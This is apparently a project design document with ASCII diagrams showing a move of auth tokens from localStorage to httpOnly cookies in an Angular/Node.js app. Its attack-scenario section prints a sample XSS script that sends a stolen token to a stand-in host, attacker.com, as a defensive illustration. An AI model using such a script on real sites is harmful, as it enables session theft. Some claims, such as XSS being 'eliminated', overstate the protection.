# Security Token Storage - Architecture Diagram

## Before (Insecure ❌)

```
┌─────────────────────────────────────────────────────────────┐
│                         CLIENT (Browser)                     │
├─────────────────────────────────────────────────────────────┤
│                                                               │
│  ┌──────────────────────────────────────────────────────┐   │
│  │         Angular Application                           │   │
│  │                                                        │   │
│  │  1. User logs in                                      │   │
│  │  2. Receives token in JSON response                   │   │
│  │  3. localStorage.setItem('token', token) ❌           │   │
│  │                                                        │   │
│  │  VULNERABLE TO:                                       │   │
│  │  • XSS attacks can steal tokens                       │   │
│  │  • Malicious scripts can access localStorage          │   │
│  │  • Token visible in browser DevTools                  │   │
│  └──────────────────────────────────────────────────────┘   │
│                          ▲                                    │
│                          │                                    │
│                          │ JSON Response                      │
│                          │ { token: "xyz..." }                │
│                          │                                    │
└──────────────────────────┼───────────────────────────────────┘
                           │
                           │ HTTP Request
                           │ Authorization: Bearer xyz...
                           │ (manually added)
                           │
┌──────────────────────────▼───────────────────────────────────┐
│                      SERVER (Node.js)                         │
├─────────────────────────────────────────────────────────────┤
│                                                               │
│  • Generates token                                            │
│  • Sends token in response body ❌                            │
│  • Reads token from Authorization header                      │
│  • No cookie management                                       │
│                                                               │
└─────────────────────────────────────────────────────────────┘
```

---

## After (Secure ✅)

```
┌─────────────────────────────────────────────────────────────┐
│                         CLIENT (Browser)                     │
├─────────────────────────────────────────────────────────────┤
│                                                               │
│  ┌──────────────────────────────────────────────────────┐   │
│  │         Angular Application                           │   │
│  │                                                        │   │
│  │  1. User logs in                                      │   │
│  │  2. Receives success response (NO token) ✅           │   │
│  │  3. No manual token storage needed ✅                 │   │
│  │  4. Cookies managed automatically by browser ✅       │   │
│  │                                                        │   │
│  │  PROTECTED FROM:                                      │   │
│  │  ✅ XSS attacks cannot access httpOnly cookies        │   │
│  │  ✅ Tokens not visible in JavaScript                  │   │
│  │  ✅ Automatic secure transmission                     │   │
│  └──────────────────────────────────────────────────────┘   │
│                          ▲                                    │
│                          │                                    │
│                          │ JSON Response                      │
│  ┌─────────────────┐    │ { success: true, user: {...} }     │
│  │  Secure Cookies │◄───┤ Set-Cookie: auth_token=...;        │
│  │                 │    │   HttpOnly; Secure; SameSite       │
│  │  • auth_token   │    │                                    │
│  │  • refresh_token│    │                                    │
│  │                 │    │                                    │
│  │  [httpOnly]     │    │                                    │
│  │  [secure]       │    │                                    │
│  │  [sameSite]     │    │                                    │
│  └─────────────────┘    │                                    │
│         │               │                                    │
└─────────┼───────────────┼────────────────────────────────────┘
          │               │
          │ Cookies sent  │ HTTP Request
          │ automatically │ Cookie: auth_token=...
          │ by browser ✅ │ (automatic, no code needed)
          │               │
┌─────────▼───────────────▼────────────────────────────────────┐
│                      SERVER (Node.js)                         │
├─────────────────────────────────────────────────────────────┤
│                                                               │
│  ┌─────────────────────────────────────────────────────┐    │
│  │         Cookie Manager (cookieManager.js)            │    │
│  │                                                       │    │
│  │  • setAuthCookie(res, token)                         │    │
│  │    - httpOnly: true ✅                               │    │
│  │    - secure: true ✅                                 │    │
│  │    - sameSite: 'strict' ✅                           │    │
│  │                                                       │    │
│  │  • getAuthCookie(req)                                │    │
│  │  • clearAuthCookies(res)                             │    │
│  └─────────────────────────────────────────────────────┘    │
│                                                               │
│  Login Flow:                                                  │
│  1. Validate credentials                                      │
│  2. Generate tokens                                           │
│  3. Store in httpOnly cookies ✅                              │
│  4. Return success (NO tokens in body) ✅                     │
│                                                               │
│  API Request Flow:                                            │
│  1. Read token from cookie ✅                                 │
│  2. Validate token                                            │
│  3. Process request                                           │
│  4. Return response                                           │
│                                                               │
└─────────────────────────────────────────────────────────────┘
```

---

## Request Flow Comparison

### BEFORE (Insecure ❌)

```
┌────────┐                              ┌────────┐
│ Client │                              │ Server │
└───┬────┘                              └───┬────┘
    │                                       │
    │  POST /login {email, password}        │
    ├──────────────────────────────────────►│
    │                                       │
    │                                       │ Generate token
    │                                       │ 
    │  { token: "abc123...", user: {...} }  │
    │◄──────────────────────────────────────┤
    │                                       │
    │  ❌ Store in localStorage              │
    │  localStorage.setItem('token', ...)   │
    │                                       │
    │  GET /api/data                        │
    │  Authorization: Bearer abc123...      │
    │  ❌ Manual token from localStorage     │
    ├──────────────────────────────────────►│
    │                                       │
    │  { data: [...] }                      │
    │◄──────────────────────────────────────┤
    │                                       │
```

### AFTER (Secure ✅)

```
┌────────┐                              ┌────────┐
│ Client │                              │ Server │
└───┬────┘                              └───┬────┘
    │                                       │
    │  POST /login {email, password}        │
    ├──────────────────────────────────────►│
    │                                       │
    │                                       │ Generate token
    │                                       │ Set httpOnly cookie ✅
    │  { success: true, user: {...} }       │
    │  Set-Cookie: auth_token=abc123...;    │
    │             HttpOnly; Secure          │
    │◄──────────────────────────────────────┤
    │                                       │
    │  ✅ Browser stores cookie securely     │
    │  (No JavaScript access)               │
    │                                       │
    │  GET /api/data                        │
    │  Cookie: auth_token=abc123...         │
    │  ✅ Automatic by browser               │
    ├──────────────────────────────────────►│
    │                                       │
    │  { data: [...] }                      │
    │◄──────────────────────────────────────┤
    │                                       │
```

---

## Security Layers

```
┌─────────────────────────────────────────────────────────────┐
│                    CLIENT-SIDE SECURITY                      │
├─────────────────────────────────────────────────────────────┤
│                                                               │
│  Layer 1: No Token in JavaScript Memory                      │
│  ├─ No localStorage usage ✅                                 │
│  ├─ No sessionStorage usage ✅                               │
│  └─ Tokens inaccessible to scripts ✅                        │
│                                                               │
│  Layer 2: Automatic Cookie Management                        │
│  ├─ Browser handles storage ✅                               │
│  ├─ Browser handles transmission ✅                          │
│  └─ No developer error possible ✅                           │
│                                                               │
│  Layer 3: XSS Protection                                     │
│  ├─ httpOnly flag prevents access ✅                         │
│  ├─ Even if XSS exists, tokens safe ✅                       │
│  └─ Additional CSP headers ✅                                │
│                                                               │
└─────────────────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────────────────┐
│                    SERVER-SIDE SECURITY                      │
├─────────────────────────────────────────────────────────────┤
│                                                               │
│  Layer 1: Secure Cookie Configuration                        │
│  ├─ httpOnly: true ✅                                        │
│  ├─ secure: true (HTTPS only) ✅                             │
│  ├─ sameSite: 'strict' ✅                                    │
│  └─ appropriate maxAge ✅                                    │
│                                                               │
│  Layer 2: CORS Protection                                    │
│  ├─ credentials: true ✅                                     │
│  ├─ origin whitelist ✅                                      │
│  └─ preflight handling ✅                                    │
│                                                               │
│  Layer 3: Token Validation                                   │
│  ├─ JWT signature verification ✅                            │
│  ├─ Expiration checking ✅                                   │
│  └─ Automatic refresh flow ✅                                │
│                                                               │
└─────────────────────────────────────────────────────────────┘
```

---

## Attack Scenarios

### XSS Attack Scenario

**BEFORE (Vulnerable ❌):**
```javascript
// Malicious script injected via XSS
<script>
  // Attacker can steal token
  const token = localStorage.getItem('token');
  
  // Send to attacker's server
  fetch('https://attacker.com/steal', {
    method: 'POST',
    body: JSON.stringify({ token })
  });
  
  // Result: USER COMPROMISED ❌
</script>
```

**AFTER (Protected ✅):**
```javascript
// Malicious script injected via XSS
<script>
  // Attacker tries to steal token
  const token = localStorage.getItem('token');
  // Returns: null ✅
  
  // Tries to access cookies
  document.cookie;
  // Returns: "" (httpOnly cookies not accessible) ✅
  
  // Result: TOKEN SAFE, USER PROTECTED ✅
</script>
```

---

## Key Files & Responsibilities

```
PROJECT ROOT
│
├── server/
│   ├── utils/
│   │   └── cookieManager.js ──────────► Cookie operations
│   │
│   ├── middleware/
│   │   └── auth.js ───────────────────► Read token from cookie
│   │
│   ├── controllers/
│   │   └── users.js ──────────────────► Login/refresh with cookies
│   │
│   ├── routes/
│   │   └── auth.js ───────────────────► Logout endpoint
│   │
│   └── app.js ────────────────────────► CORS configuration
│
└── src/app/shared/
    ├── services/
    │   ├── auth.service.ts ───────────► Auth state management
    │   └── api.service.ts ────────────► withCredentials: true
    │
    └── interceptors/
        └── auth.interceptor.ts ───────► Cookie-based requests
```

---

## Benefits Summary

| Benefit | Impact |
|---------|--------|
| **XSS Protection** | ✅ Tokens cannot be stolen via JavaScript |
| **CSRF Protection** | ✅ sameSite flag prevents cross-site attacks |
| **Automatic Management** | ✅ Browser handles cookie lifecycle |
| **Reduced Complexity** | ✅ No manual token management |
| **Better Security** | ✅ Multiple layers of protection |
| **Standards Compliant** | ✅ OWASP, GDPR, PCI DSS aligned |
| **Zero Code Changes** | ✅ For most API calls after setup |
| **Backwards Compatible** | ✅ During migration period |

---

**This architecture eliminates the #1 token theft vulnerability (XSS) while simplifying the codebase! 🔒**
